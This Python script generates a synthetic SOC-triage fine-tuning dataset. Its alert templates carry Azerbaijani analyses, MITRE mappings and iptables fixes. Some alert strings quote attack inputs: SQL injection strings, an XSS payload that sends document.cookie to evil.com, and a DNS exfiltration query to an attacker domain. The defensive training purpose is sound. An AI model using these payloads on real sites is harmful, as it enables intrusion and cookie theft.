import json
import random

templates = [
    {
        "alert": "Suricata Alert: SENTINEL SQLi attempt 1=1 | Src: {src} -> Dst: {dst}:3000 | URI: /rest/products/search?q=%27%20OR%201=1--",
        "output": {
            "severity": "High",
            "mitre_id": "T1190",
            "mitre_name": "Exploit Public-Facing Application",
            "analysis": "Hücumçu veb tətbiqin axtarış parametrində klassik boolean-based SQL Injection (' OR 1=1--) yoxlayır. Məqsəd verilənlər bazası sorğusunu manipulyasiya edərək gizli məlumatları çıxarmaqdır.",
            "remediation": "iptables -A INPUT -s {src} -j DROP && WAF-da SQLi qaydalarını bloklama rejiminə keçirin."
        }
    },
    {
        "alert": "Suricata Alert: SENTINEL SQLi UNION SELECT | Src: {src} -> Dst: {dst}:3000 | URI: /rest/products/search?q=x%27))%20UNION%20SELECT%201,2,3--",
        "output": {
            "severity": "Critical",
            "mitre_id": "T1190",
            "mitre_name": "Exploit Public-Facing Application",
            "analysis": "UNION-based SQL Injection hücumu aşkarlandı. Hücumçu cədvəl sütunlarının sayını müəyyənləşdirib bazadan birbaşa məlumat oxumağa çalışır.",
            "remediation": "iptables -A INPUT -s {src} -j DROP && Tətbiqdə parameterized queries istifadə olunduğunu təsdiqləyin."
        }
    },
    {
        "alert": "Suricata Alert: SENTINEL Port scan SYN burst | Src: {src} -> Dst: {dst} | Ports: 1-1000 | Protocol: TCP SYN",
        "output": {
            "severity": "Medium",
            "mitre_id": "T1046",
            "mitre_name": "Network Service Discovery",
            "analysis": "Mənbə IP qısa müddətdə çoxsaylı portlara TCP SYN paketləri göndərərək açıq servisləri və versiyaları kəşf etməyə (Nmap SYN scan) çalışır.",
            "remediation": "iptables -A INPUT -s {src} -j DROP && Xarici şəbəkəyə açıq lazımsız portları bağlayın."
        }
    },
    {
        "alert": "Suricata Alert: SENTINEL Nikto scanner | Src: {src} -> Dst: {dst}:3000 | User-Agent: Mozilla/5.00 (Nikto/2.6.1)",
        "output": {
            "severity": "Medium",
            "mitre_id": "T1595.002",
            "mitre_name": "Active Scanning: Vulnerability Scanning",
            "analysis": "Avtomatlaşdırılmış veb zəiflik skaneri (Nikto) tətbiqin gizli qovluqlarını, konfiqurasiya fayllarını və məlum CVE boşluqlarını yoxlayır.",
            "remediation": "iptables -A INPUT -s {src} -j DROP && Reverse proxy üzərindən şübhəli User-Agent sorğularını məhdudlaşdırın."
        }
    },
    {
        "alert": "Detection Model Alert: DDoS (Confidence: 0.99) | Src: {src} -> Dst: {dst}:80 | Flow Packets/s: 18500 | Avg Packet Size: 54 bytes",
        "output": {
            "severity": "Critical",
            "mitre_id": "T1498",
            "mitre_name": "Network Denial of Service",
            "analysis": "Yüksək tezlikli və kiçik ölçülü paket axını müşahidə olunur. Bu, hədəf serverin resurslarını tükətməyə yönəlmiş SYN/UDP flood DDoS hücumudur.",
            "remediation": "iptables -A INPUT -s {src} -j DROP && Rate-limiting və SYN cookies aktivləşdirin."
        }
    },
    {
        "alert": "Detection Model Alert: SSH-Patator Brute Force (Confidence: 0.98) | Src: {src} -> Dst: {dst}:22 | Failed Auth Attempts: 140/min",
        "output": {
            "severity": "High",
            "mitre_id": "T1110.001",
            "mitre_name": "Brute Force: Password Guessing",
            "analysis": "SSH servisinə qarşı avtomatlaşdırılmış parol sındırma (Brute Force) hücumu gedir. Uğurlu giriş baş verərsə, sistem tam ələ keçirilə bilər.",
            "remediation": "iptables -A INPUT -s {src} -j DROP && SSH üçün parol girişini bağlayıb yalnız SSH Key aktiv edin."
        }
    },
    {
        "alert": "Autoencoder Zero-Day Anomaly Alert (MSE: 0.421 > Threshold: 0.079) | Src: {src} -> Dst: {dst}:4444 | Outbound encrypted payload",
        "output": {
            "severity": "Critical",
            "mitre_id": "T1071.001",
            "mitre_name": "Application Layer Protocol: Web Protocols (C2)",
            "analysis": "Zero-Day anomaliya modeli normal trafik profilindən kəskin fərqlənən çıxış bağlantısı (4444 portu) aşkarladı. Bu, Reverse Shell və ya Command & Control (C2) kanalına işarə edir.",
            "remediation": "iptables -A OUTPUT -d {dst} -j DROP && Zədələnmiş hostu şəbəkədən təcrid (isolate) edib prosesləri yoxlayın."
        }
    },
    {
        "alert": "Suricata Alert: Cross-Site Scripting (XSS) payload | Src: {src} -> Dst: {dst}:3000 | URI: /#/search?q=<script>fetch('http://evil.com/'+document.cookie)</script>",
        "output": {
            "severity": "High",
            "mitre_id": "T1059.007",
            "mitre_name": "Command and Scripting Interpreter: JavaScript",
            "analysis": "Reflected XSS hücumu ilə istifadəçinin sessiya kukilərini (cookies) kənar serverə oğurlamaq cəhdi aşkarlandı.",
            "remediation": "iptables -A INPUT -s {src} -j DROP && Content-Security-Policy (CSP) başlıqlarını və input sanitization tətbiq edin."
        }
    },
    {
        "alert": "Suricata Alert: Outbound DNS Tunneling Suspected | Src: {src} -> Dst: 8.8.8.8:53 | Query: a9f8e7d6c5b4a3f2e1.exfil.attacker-domain.xyz",
        "output": {
            "severity": "High",
            "mitre_id": "T1048.003",
            "mitre_name": "Exfiltration Over Alternative Protocol: DNS",
            "analysis": "Uzun və yüksək entropiyalı subdomain sorğuları DNS protokolu üzərindən gizli məlumat sızdırılmasına (Data Exfiltration) işarə edir.",
            "remediation": "iptables -A OUTPUT -s {src} -p udp --dport 53 -j DROP && Hostu karantinə alıb DNS loqlarını analiz edin."
        }
    },
    {
        "alert": "Suricata Alert: Internal Admin Vulnerability Scan | Src: 10.0.0.5 -> Dst: {dst} | User-Agent: Nessus-Scanner-Internal | Scheduled Maintenance Window",
        "output": {
            "severity": "False Positive",
            "mitre_id": "None",
            "mitre_name": "Authorized Security Assessment",
            "analysis": "Trafik daxili təhlükəsizlik komandasının whitelist-də olan skaner IP-sindən (10.0.0.5) planlı yoxlama zamanı gəlir. Zərərli fəaliyyət deyil.",
            "remediation": "Bloklama tələb olunmur. Alert-i False Positive kimi bağlayın."
        }
    },
    {
        "alert": "Detection Model Alert: BENIGN Healthcheck Burst | Src: 172.18.0.1 -> Dst: {dst}:3000 | URI: /rest/admin/application-version | Interval: 5s",
        "output": {
            "severity": "False Positive",
            "mitre_id": "None",
            "mitre_name": "Normal Service Monitoring",
            "analysis": "Docker gateway IP-sindən gələn müntəzəm sağlamlıq yoxlaması (healthcheck) sorğusudur. Hücum əlaməti yoxdur.",
            "remediation": "Bloklama tələb olunmur. Monitoring IP-ni istisna siyahısına əlavə edin."
        }
    }
]

src_ips = ["172.18.0.3", "192.168.1.45", "45.33.32.156", "185.220.101.4", "10.10.14.22", "91.132.147.88"]
dst_ips = ["172.18.0.2", "10.0.1.10", "10.0.1.15", "192.168.10.5"]

dataset = []
for _ in range(450):
    t = random.choice(templates)
    src = random.choice(src_ips)
    dst = random.choice(dst_ips)
    alert_text = t["alert"].format(src=src, dst=dst)
    out_obj = dict(t["output"])
    out_obj["remediation"] = out_obj["remediation"].format(src=src, dst=dst)
    dataset.append({
        "instruction": "Sən peşəkar SOC Analitikisən. Verilən təhlükəsizlik alertini analiz et və yalnız JSON formatında severity, mitre_id, mitre_name, analysis və remediation sahələrini qaytar.",
        "input": alert_text,
        "output": json.dumps(out_obj, ensure_ascii=False)
    })

with open("llm/data/soc_triage.jsonl", "w", encoding="utf-8") as f:
    for row in dataset:
        f.write(json.dumps(row, ensure_ascii=False) + "\n")

print(f"SOC Triage dataset yaradildi: {len(dataset)} numune -> llm/data/soc_triage.jsonl")
